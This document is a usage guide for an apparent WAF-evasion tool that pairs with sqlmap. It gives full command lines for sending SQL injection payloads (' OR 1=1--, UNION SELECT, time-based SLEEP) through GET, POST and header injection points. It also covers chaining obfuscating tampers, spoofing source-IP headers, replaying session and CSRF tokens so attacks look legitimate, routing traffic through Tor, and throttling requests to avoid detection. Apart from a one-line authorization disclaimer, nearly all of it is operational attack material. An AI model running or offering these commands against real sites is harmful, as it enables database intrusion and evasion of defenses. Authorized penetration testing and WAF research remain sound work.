# HOWTO.md — Tamper Usage Examples

These examples are for authorized testing only. Do not run them against
systems you do not own or have explicit permission to assess.

## Setup

From the repository root:

```bash
python3 -m venv .venv
source .venv/bin/activate
python -m pip install -r requirements.txt
```

The `sqlmap.py` commands below assume sqlmap is installed separately and is
available in your current directory or `PATH`. The `tamper.py` command is the
tool in this repository.

## Quick start

```bash
# Preview the request without sending network traffic
python tamper.py -u "https://authorized.example/item?id=1" \
  -p "' OR 1=1--" --dry-run

# Basic scan against a GET parameter
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --random-agent -v

# POST request with data
python tamper.py -u "http://target.com/login.php" -m POST \
  -D "user=admin&pass=test" \
  -p "' OR 1=1--" --random-agent -v
```

---

## 1. Basic workflow

### Step 1 — Find the blocked payload with sqlmap

```bash
python sqlmap.py -u 'http://target.com/index.php?id=Price_ASC' --dbs --random-agent -v 3
```

Copy the blocked payload, e.g. `') AND 8716=4837 AND ('yajr'='yajr`

### Step 2 — Feed it to Tamper

```bash
python tamper.py \
  -u 'http://target.com/index.php?id=Price_ASC' \
  -p "') AND 8716=4837 AND ('yajr'='yajr" \
  --random-agent -v
```

### Step 3 — Use the suggested tamper(s) with sqlmap

```bash
python sqlmap.py -u 'http://target.com/index.php?id=Price_ASC' --dbs \
  --random-agent -v 3 --tamper=versionedkeywords,space2comment
```

---

## 2. Injection points

### GET parameter injection (explicit marker `%%` or `*`)

```bash
# legacy marker
python tamper.py --url "http://target.com/index/id/%%10%%" \
  -p "-1234 AND 4321=4321-- AAAA" --random-agent -v

# SQLMap-style marker
python tamper.py --url "http://target.com/index/id/*" \
  -p "-1234 AND 4321=4321-- AAAA" --random-agent -v
```

The `%%...%%` or `*` placeholder tells Tamper exactly where to inject.
Without a marker, Tamper injects into every `key=value` pair it finds.

### POST data injection

```bash
python tamper.py --url "http://target.com/index/id/" \
  -m POST -D 'test=%%10%%' \
  -p "-1234 AND 4321=4321-- AAAA" --random-agent -v

# or SQLMap-style: -D 'test=1*'
```

### Header injection

```bash
python tamper.py --url "http://target.com/index/id/" \
  -H 'User-Agent: Mozilla/5.0%%inject%%' \
  -H 'X-Custom: *' \
  -p "-1234 AND 4321=4321-- AAAA" --random-agent -v
```

### GET + POST simultaneously

Tamper probes **all** GET and POST injection points in a single run:

```bash
python tamper.py --url "http://target.com/page.php?cat=1" \
  -m POST -D "search=test" \
  -p "' OR 1=1--"
```

---

## 3. Tamper concatenation (manual)

Chain specific tampers by hand:

```bash
python tamper.py --url "http://target.com/index/id/%%10%%" \
  -p "-1234 AND 4321=4321-- AAAA" \
  --concat "equaltolike,htmlencode,space2comment" \
  --random-agent -v
```

---

## 4. Auto-combination

When no single tamper works, Tamper automatically chains tampers together at increasing depths (pairs, triples, …) until a bypass is found. A live progress bar shows combo count during long sweeps.

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR SLEEP(5)--" \
  --auto-combine --max-depth 3 --threads 10
```

| Flag | Default | Description |
|------|---------|-------------|
| `--auto-combine` | on | Enable auto-chaining |
| `--no-auto-combine` | — | Disable it |
| `--max-depth 3` | 3 | Max chain length (2=pairs, 3=triples, …) |

If a `--waf-headers-all` sweep ran first, the header that produced the most
near-miss responses is reused for every combination (`auto-combination: …,
header=X-True-IP`) instead of being rotated at random.

---

## 5. WAF detection

Tamper probes the target with attack payloads and matches response headers/content against 62 known WAF signatures. Detected WAFs are reported automatically during scanning.

### List available detectors

```bash
python tamper.py --list-waf
```

### Detection flow

1. Sends SQLi/XSS/path-traversal payloads to the target
2. Checks response headers and body against WAF fingerprints
3. Reports matches (e.g. "WAF identified as: CloudFlare")

---

## 6. WAF header bypass (`--waf-headers` / `--waf-headers-all`)

Some WAFs (and the apps behind them) trust a client-supplied source-IP header
to decide who gets a 403. Tamper ships 37 spoofed-IP headers
(`X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`, `X-True-IP`, …) and can use
them two ways:

### Rotate — one header per request

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers -v
```

Each request sends exactly one bypass header, cycling through all 37. Cheap
(no extra requests), but a tamper is only tried with whichever header is up
at that moment.

### Exhaustive sweep — every tamper × every header

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers-all -v
```

Every tamper is now tested against every header, so a hit is fully
attributed. Verbose shows the winning header inline:

```
return HTTP code "200", a potential tamper is found: "between" (header: X-True-IP)
```

This multiplies requests: 51 general tampers × 37 headers ≈ 1,900 requests.
Pair with `--threads`/`--delay` for large runs:

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --waf-headers-all --threads 10 --delay 0.2 -v
```

Headers you already set with `-H` are never overridden. If only the header
helped (not the tamper), try `-H 'X-True-IP: 127.0.0.1'` directly with sqlmap.

---

## 7. Sessions & CSRF tokens (`--session` / `--fetch-tokens`)

A WAF rarely blocks you outright — often it just drops requests that don't
carry a valid session or CSRF token. Tamper can acquire and replay those
automatically so your tampered payloads arrive looking like legitimate traffic.

```bash
python tamper.py -u "http://target.com/login.php" -m POST \
  -D "user=admin&pass=x" \
  -p "' OR 1=1--" \
  --session --fetch-tokens --random-agent -v
```

### `--session` — cookie jar

- On startup Tamper issues one plain GET to the target URL and records every
  `Set-Cookie` (PHPSESSID, SID, cf_token, …).
- All later requests send the full jar back in the `Cookie` header.
- A cookie you already set with `-c` is used as the starting point and kept.

### `--fetch-tokens` — CSRF/auth tokens

- Scans each response body for token-like fields:
  - `<input type="hidden" name="csrf_token" value="...">`
  - `<meta name="csrf-token" content="...">`
  - `"access_token": "..."` / `csrfToken = "..."` in JS or JSON
- Replays them as headers (`csrf_token` → `X-CSRF-Token`) and appends them to
  POST bodies (`&csrf_token=...`).
- Existing form fields are never touched, so tampered payloads aren't
  double-encoded.
- If tokens go stale mid-run (a burst of `401` responses), Tamper clears them
  and re-fetches automatically:

```text
INFO auth tokens appear stale (repeated 401) — refreshing session...
```

### Typical flow with a token-gated target

1. Tamper GETs the login page → stores PHPSESSID + csrf_token
2. Baseline POST (no payload) → 200
3. Payload POST → 403 (WAF blocks)
4. A tamper that evades the WAF → 200 with a *different* body → reported as a hit

If your target sends tokens via `Set-Cookie` (e.g. Cloudflare's `cf_clearance`,
a login `csrf` cookie), `--session` alone is enough.

---

## 8. Content-aware detection (`--success-regex` / `--failure-regex`)

Many WAFs return HTTP 200 with a block page. Use regex on the response body:

```bash
# Success = body must contain "Welcome, admin"
python tamper.py -u "http://target.com/login.php" -m POST \
  -D "user=admin&pass=PAYLOAD" \
  -p "' OR 1=1--" \
  --success-regex "Welcome, admin"

# Failure = body must NOT contain "blocked" or "captcha"
python tamper.py -u "http://target.com/search.php?q=test" \
  -p "' UNION SELECT 1,2,3--" \
  --failure-regex "blocked|captcha" -v

# Combine both
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" \
  --success-regex "admin panel" \
  --failure-regex "403 Forbidden|Access Denied|WAF" -v
```

---

## 9. Multiple payloads from a file

```bash
# payloads.txt (one per line, # = comment)
' OR 1=1--
" OR 1=1--
') OR 1=1--
1 AND 1=1
1' AND '1'='1

# Run them all
python tamper.py -u "http://target.com/page.php?id=PAYLOAD" \
  -p @payloads.txt -v -o results.json
```

---

## 10. Rate limiting (`--delay`)

Avoid triggering rate-based WAF rules. Delay is thread-safe — requests are serialized with a lock.

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --delay 0.5 --threads 3
```

### The 429 baseline trap

If the baseline request itself returns **429 Too Many Requests**, you are
being rate-limited — long auto-combine sweeps (depth 3 = thousands of
requests) trip anti-bot throttles mid-run. Every result is then compared
against a throttled baseline, so the output is unreliable. Slow down:

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --delay 1.0 --threads 2 --random-agent --session
```

### Auto-retry on 429/503

Tamper now retries `429 Too Many Requests` and `503 Service Unavailable`
responses with exponential backoff (1s, 2s, 4s …) before calling them
"blocked", so brief throttle spikes don't pollute the results:

```text
WARN rate limited (429) — backing off 1.0s, retry 1/3
```

Each retry is counted in the end-of-run `error summary` under `rate limited`.
Repeated hits still mean you're scanning too fast for the target.

### Re-baseline on sustained throttling

If the target keeps returning 429/503, Tamper re-fetches a clean baseline
instead of comparing every later result against a throttled response:

```text
INFO target rate-limited — refreshing baseline...
INFO baseline refreshed: code=200
```

---

## 11. Reading the output

Every request is compared against the **baseline** (one clean request, no
payload). What the lines mean:

```text
INFO return HTTP code "200", a potential tamper is found: "space2comment" via GET:id
```
A real bypass — the WAF let the payload through. This is what you're hunting.
The `via GET:id` suffix pinpoints which injection surface worked (`via
POST:user`, `via header:X-Forwarded-For`, …), so you know the exact parameter
to hand to sqlmap:

```bash
python sqlmap.py -u 'http://target.com/page.php?id=1' --dbs \
  --tamper=space2comment
```

`--stop-on-first` makes the sweep stop at the first bypass instead of testing
every remaining tamper — handy for quick recon when one working tamper is
enough:

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --stop-on-first
```

At the end of a successful run Tamper prints a ready-to-paste sqlmap command
with the winning tampers and the injection surfaces that worked:

```text
  suggested sqlmap command:

  python sqlmap.py -u "http://target.com/page.php?id=1" -D "user=admin&pass=x" --tamper="space2comment,equaltolike" --dbms=mysql    # worked via: POST:user
```

```text
WARN return HTTP error code: "403" for tamper "equaltolike,multiplespaces"
     (depth 2)  diff: code 200→403, size +1496, content-type changed
```
Still blocked. The `diff` is baseline vs. that combo's response:

- `code 200→403` — the WAF blocked the tampered payload
- `size +1496` — the response grew ~1.5 KB
- `content-type changed` — that bigger body is the WAF's block page, not your
  app

A 400 or 404 in these lines is another flavour of "blocked". Only the `200 …
potential tamper is found` lines count as successes; the 403/400/404 WARN
spam during auto-combine is expected noise.

```text
diff: code 429→400, size -17
```
Here the **baseline** was 429 (rate-limited), not 200 — see the trap above.

---

## 12. Proxy support

### HTTP proxy
```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --proxy "http://127.0.0.1:8080"
```

### SOCKS5 (Tor)
```bash
# Start Tor first:  tor --SOCKSPort 9050

python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" --socks5 127.0.0.1:9050 --delay 1.0
```

Requires `pip install PySocks`.

---

## 13. Saving results

```bash
python tamper.py -u "http://target.com/page.php?id=1" \
  -p "' OR 1=1--" -o found.json -v
```

Output is JSON Lines (one object per payload):

```json
{"timestamp": "14:32:05", "payload": "' OR 1=1--", "tampers": ["base64encode", "space2comment"], "combo": null, "injection": {"space2comment": {"injection": "GET:id", "header": null}}}
```

When `--waf-headers-all` or rotation produced the bypass, the `header` field
records which WAF-bypass header was in use; `injection` records the surface
that worked.

---

## 14. Tamper priority hints

9 tampers have built-in priorities. Add `__tamper_priority__` to custom tampers:

```python
# tamper/general_base64encode.py
__tamper_priority__ = 10

def general_base64encode(payload):
    return ...
```

Higher values tried first. Built-in priorities:

| Priority | Tampers |
|----------|---------|
| 3 | `space2comment`, `between` |
| 2 | `charencode`, `charunicodeencode`, `equaltolike`, `randomcomments` |
| 1 | `lowercase`, `percentage`, `randomcase` |

---

## 15. List available tampers and WAFs

```bash
python tamper.py -g            # list all 79 tampers
python tamper.py --list-waf    # list all 62 WAF detectors

# Filter by DBMS
python tamper.py -g | grep mysql
```

---

## Full workflow example

```bash
# 1. List what's available
python tamper.py -g | grep -E "general|mysql" | head -20

# 2. Run the scan
python tamper.py \
  -u "http://target.com/page.php?id=1" \
  -p "') AND 8716=4837 AND ('yajr'='yajr" \
  --dbms mysql \
  --random-agent \
  --delay 0.3 \
  --threads 8 \
  --failure-regex "blocked|captcha|forbidden" \
  --auto-combine --max-depth 3 \
  -o found.json \
  -v

# 3. Feed winning tampers to sqlmap
python sqlmap.py -u 'http://target.com/page.php?id=1' --dbs \
  --random-agent -v 3 \
  --tamper=versionedkeywords,space2comment,base64encode
```
